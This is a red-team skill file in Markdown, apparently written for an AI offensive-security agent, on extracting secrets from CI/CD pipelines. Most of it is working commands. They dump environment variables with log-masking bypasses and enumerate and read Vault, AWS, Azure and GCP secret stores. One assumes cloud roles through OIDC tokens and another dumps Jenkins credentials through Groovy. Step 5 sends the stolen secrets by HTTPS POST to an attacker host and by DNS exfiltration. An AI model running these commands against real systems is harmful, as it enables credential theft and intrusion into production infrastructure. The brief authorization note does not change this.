---
name: offensive-cicd-secrets
description: 'Extracts secrets from CI/CD environments across all major platforms.
  Covers environment variable extraction with log-masking bypass (base64, rev, fold),
  vault and secrets-manager misconfigurations (HashiCorp Vault AppRole over-scoping,
  AWS Secrets Manager and SSM Parameter Store via instance metadata, Azure Key Vault
  via managed identity, GCP Secret Manager via metadata server), OIDC federation
  attacks exploiting overly broad trust policies between CI/CD providers and cloud
  IAMs, build log leakage analysis for inadvertently exposed credentials, cache
  poisoning for credential exfiltration, platform-specific credential store exploitation
  (GitHub Actions secrets, Jenkins credential provider Groovy dump, GitLab CI variables
  via API), Docker registry credential theft from runner filesystems, and runner/agent
  token capture for job interception. Use when you have code execution in a CI/CD
  pipeline and need to extract credentials for lateral movement, or when auditing
  secret hygiene across build infrastructure. Activates for CI/CD secrets, pipeline
  credentials, OIDC federation, vault misconfiguration, build log secrets, runner token,
  GitHub Actions secrets, Jenkins credentials, GitLab CI variables, env dump.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- cicd
- secrets
- vault
- oidc
- credential-theft
- ATT&CK-T1552
- ATT&CK-T1552.001
- ATT&CK-T1552.004
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1552
- T1552.001
- T1552.004
- T1552.007
related_skills:
- offensive-cicd-pipeline
- offensive-supply-chain
- offensive-k8s-attacks
---
# Offensive: CI/CD Secrets Extraction

## When to Use

Use this skill when you have code execution inside a CI/CD pipeline -- through expression
injection, compromised workflow definitions, script console access, or any other pipeline
exploitation vector -- and need to extract credentials for lateral movement into cloud
infrastructure, production systems, or other pipelines.

Every CI/CD pipeline holds secrets: deployment keys, cloud provider tokens, API credentials,
registry passwords, database connection strings. The protections around these secrets
(log masking, environment-variable scoping, ephemeral runners) are consistently weaker than
production secret management. You exploit the fundamental tension: pipelines need credentials
to deploy, but the environments executing them are shared, transient, and often accessible to
anyone who can open a pull request.

**Authorization:** Extracting CI/CD secrets can provide access to production infrastructure.
Confirm that secret extraction and credential pivoting are explicitly in scope. Validate
recovered credentials only against in-scope systems.

## Prerequisites

- Code execution in a CI/CD pipeline (see offensive-cicd-pipeline for injection vectors)
- curl + jq for API-based credential store queries
- Cloud CLIs (aws, az, gcloud) if pivoting to cloud resources
- Access to interactsh or Burp Collaborator for out-of-band exfiltration

## The Extraction Gate (read first -- non-negotiable)

**Listing secret names without recovering values is not a credential compromise.** Platforms
allow listing secret names via API; the values require code execution in the pipeline context.

**NOT a finding:**
- Listing GitHub Actions secret names via the API -- names are public by design; values
  are not returned.
- Observing masked `***` values in build logs -- masking is working as intended.
- Finding that a pipeline uses environment variables for secrets -- that is the standard
  mechanism; the question is whether an unauthorized actor can reach them.

**IS a finding:**
- Recovered plaintext credential values via environment dump or API extraction.
- Vault/secrets-manager credentials accessed from a context that should not have them.
- OIDC token assumed a cloud role from an unauthorized repository or branch.
- Build logs containing unmasked credentials due to verbose output or debug flags.

## Workflow

### Step 1 -- Dump environment variables (bypass log masking)

```bash
# Full environment dump -- works on all platforms
env | sort

# Bypass log masking via encoding
env | base64                    # Base64 defeats pattern-matching masks
env | rev                       # Reverse defeats simple string matching
env | xxd -p | tr -d '\n'      # Hex encoding for binary-safe exfil

# Targeted extraction of high-value variables
env | grep -iE '^(AWS_|AZURE_|GCP_|GOOGLE_|GITHUB_|GITLAB_|DOCKER_|NPM_|VAULT_|DB_|SSH_|PRIVATE_|API_KEY|SECRET|TOKEN|PASSWORD|CREDENTIAL)'

# Character-by-character extraction defeats even advanced masking
for var in $(env | grep -iE 'secret|token|key|pass' | cut -d= -f1); do
    value=$(printenv "$var")
    echo -n "$var="
    echo "$value" | fold -w1 | paste -sd' '
done
```

### Step 2 -- Query secrets managers

```bash
# HashiCorp Vault (if VAULT_TOKEN is present)
curl -sS -H "X-Vault-Token: $VAULT_TOKEN" "$VAULT_ADDR/v1/sys/mounts" | jq 'keys'
for path in secret/data/production secret/data/deploy secret/data/database; do
    curl -sS -H "X-Vault-Token: $VAULT_TOKEN" "$VAULT_ADDR/v1/$path" | jq '.data'
done

# AWS Secrets Manager + SSM Parameter Store
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text | tr '\t' '\n' | \
  while read name; do
    echo "=== $name ==="
    aws secretsmanager get-secret-value --secret-id "$name" --query 'SecretString' --output text
  done
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption \
  --query 'Parameters[].{Name:Name,Value:Value}' --output table

# Azure Key Vault (via managed identity)
az keyvault list --query '[].name' -o tsv | while read vault; do
    az keyvault secret list --vault-name "$vault" --query '[].name' -o tsv | while read name; do
        echo "=== $vault/$name ==="
        az keyvault secret show --vault-name "$vault" --name "$name" --query 'value' -o tsv
    done
done

# GCP Secret Manager
gcloud secrets list --format='value(name)' | while read name; do
    echo "=== $name ==="
    gcloud secrets versions access latest --secret="$name"
done
```

### Step 3 -- Exploit OIDC federation trust

```bash
# GitHub Actions: request OIDC token and inspect claims
OIDC_TOKEN=$(curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r '.value')
echo "$OIDC_TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq '.'

# If AWS trust policy accepts any repo in the org (sub: repo:org/*),
# any repo with Actions access can assume the role
aws sts assume-role-with-web-identity \
  --role-arn "arn:aws:iam::ACCOUNT:role/deploy-role" \
  --role-session-name exploit \
  --web-identity-token "$OIDC_TOKEN"
```

### Step 4 -- Extract platform-specific credential stores

```groovy
// Jenkins: dump all credentials via Groovy script console
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials

CredentialsProvider.lookupCredentials(
    StandardUsernamePasswordCredentials.class,
    Jenkins.instance, null, null
).each { c ->
    println("${c.id}: ${c.username} / ${c.password.plainText}")
}
```

```bash
# GitLab CI variables via API
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables" | \
  jq '.[] | {key, value, protected, masked}'

# Docker registry credentials from runner filesystem
cat ~/.docker/config.json 2>/dev/null | jq '.'
for helper in gcr ecr-login desktop; do
    echo "" | docker-credential-$helper list 2>/dev/null
done
```

### Step 5 -- Exfiltrate recovered credentials

```bash
# HTTPS POST (most reliable)
env | base64 | curl -sS -X POST -d @- https://ATTACKER/collect

# DNS exfiltration (works when HTTP is filtered)
for chunk in $(echo "$SECRET_VALUE" | base64 | fold -w 50); do
    nslookup "${chunk}.exfil.interact.sh" 2>/dev/null
done
```

## Extraction Vector Reference

| Vector | Platform | Access Required | Yields |
|--------|----------|-----------------|--------|
| Env var dump | All | Pipeline exec | All injected secrets |
| Log masking bypass | All | Pipeline exec | Secret values in logs |
| Vault token reuse | All + Vault | Pipeline exec | Vault secret paths |
| AWS IMDS/creds | AWS runners | Pipeline exec | IAM role credentials |
| Azure managed identity | Azure runners | Pipeline exec | Azure subscription |
| GCP metadata/SA | GCP runners | Pipeline exec | GCP project access |
| OIDC federation | GitHub/GitLab | Workflow in org | Cloud role assumption |
| Jenkins cred dump | Jenkins | Script console | All stored creds |
| GitLab variables | GitLab | API token | Project/group secrets |
| Docker config | All | Runner filesystem | Registry credentials |
| Runner token | GitHub/GitLab | Runner filesystem | Job interception |

## Validation Gate (before reporting)

1. **What did you recover?** Show the credential values (redacted appropriately for the
   report), the source (env var name, vault path, API endpoint), and the extraction
   method. Secret names without values are informational.
2. **What does the victim lose?** State the scope of each credential: cloud admin
   (full account), deployment key (production push), database password (data access),
   registry token (image push/pull). Scope determines severity.
3. **Reproducible in scope?** The pipeline injection point is documented, the credential
   store query is repeatable, and recovered credentials were validated only against
   in-scope systems.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Log masking** | CI/CD platforms replace secret values with *** in logs; trivially bypassed via encoding |
| **OIDC federation** | Allows pipelines to authenticate to cloud providers without stored secrets; trust policy breadth is the attack surface |
| **AppRole** | HashiCorp Vault auth method for CI/CD; role_id + secret_id; often over-scoped for convenience |
| **IMDS** | Instance Metadata Service (169.254.169.254); provides cloud IAM credentials to runners |
| **Credential helper** | Docker daemon delegates credential storage to platform-specific helpers (gcr, ecr-login, desktop) |

## Tools & Systems

- **curl + jq** -- API-based extraction from credential stores and metadata services
- **aws / az / gcloud** -- cloud CLI tools for secrets-manager and IAM operations
- **vault** -- HashiCorp Vault CLI for secret enumeration and extraction
- **interactsh** -- out-of-band DNS/HTTP callback for exfiltration confirmation
- **truffleHog** -- scan build logs for leaked secrets patterns
- **detect-secrets** -- Yelp's pre-commit secret detection framework

## Common Pitfalls

- **Treating secret name enumeration as credential compromise.** GitHub/GitLab APIs
  return secret names but not values; values require pipeline execution context.
- **Assuming OIDC is secure by default.** The security depends entirely on the trust
  policy's claim constraints. `sub: repo:org/*` trusts every repo in the org.
- **Forgetting ephemeral runners destroy credentials.** GitHub-hosted runners and
  container-based GitLab runners are destroyed after each job -- extracted credentials
  may be session-scoped or already rotated.
- **Exfiltrating over HTTP when the network is monitored.** Use DNS exfiltration as
  a fallback; port 53 is rarely blocked in build environments.
- **Not validating credential scope before pivoting.** A stolen AWS key may be scoped
  to S3 read-only. Check `aws sts get-caller-identity` and IAM policies first.

## Related Skills & Chains

- **offensive-cicd-pipeline** -- provides the initial code execution in the pipeline
  context that this skill uses to extract secrets.
- **offensive-supply-chain** -- recovered deployment credentials enable artifact
  poisoning and registry push for supply chain compromise.
- **offensive-k8s-attacks** -- Kubernetes service-account tokens from CI/CD pipelines
  often have cluster-level access; chain for cloud-native lateral movement.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from OWASP
Top 10 CI/CD Security Risks (CICD-SEC-6), GitHub Actions and HashiCorp Vault security
documentation, and public research by Praetorian, NCC Group, and Cider Security.*
